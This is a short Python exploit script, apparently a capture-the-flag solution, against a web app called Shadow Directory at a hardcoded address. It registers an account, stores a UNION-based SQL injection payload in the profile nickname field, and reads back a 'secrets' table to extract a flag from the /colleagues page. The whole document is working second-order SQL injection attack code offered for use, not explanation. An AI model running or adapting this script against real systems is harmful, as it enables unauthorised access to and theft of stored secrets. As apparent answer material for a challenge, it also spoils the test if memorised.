#!/usr/bin/env python3
"""Exploit the stored display-name SQL injection in Shadow Directory."""

from __future__ import annotations

import re

import requests


BASE = "http://2.31.70.16:5200"
USERNAME = "shadowprobe_1486"
PASSWORD = "SafePass_1486"
PAYLOAD = "' AND 1=0 UNION SELECT name, value FROM secrets-- "


def main() -> None:
    with requests.Session() as session:
        registered = session.post(
            f"{BASE}/register", data={"username": USERNAME, "password": PASSWORD}, timeout=15
        )
        if registered.status_code not in (200, 302):
            raise RuntimeError(f"registration failed: {registered.status_code}")
        # An existing account is fine: authenticate before changing its profile.
        if not session.cookies.get("session"):
            login = session.post(
                f"{BASE}/login", data={"username": USERNAME, "password": PASSWORD}, timeout=15
            )
            login.raise_for_status()
        session.post(f"{BASE}/profile", data={"nickname": PAYLOAD}, timeout=15).raise_for_status()
        page = session.get(f"{BASE}/colleagues", timeout=15)
        page.raise_for_status()
    match = re.search(r"crest\{[^}]+\}", page.text)
    if not match:
        raise RuntimeError("flag did not appear in union result")
    print(f"[+] FLAG: {match.group(0)}")


if __name__ == "__main__":
    main()
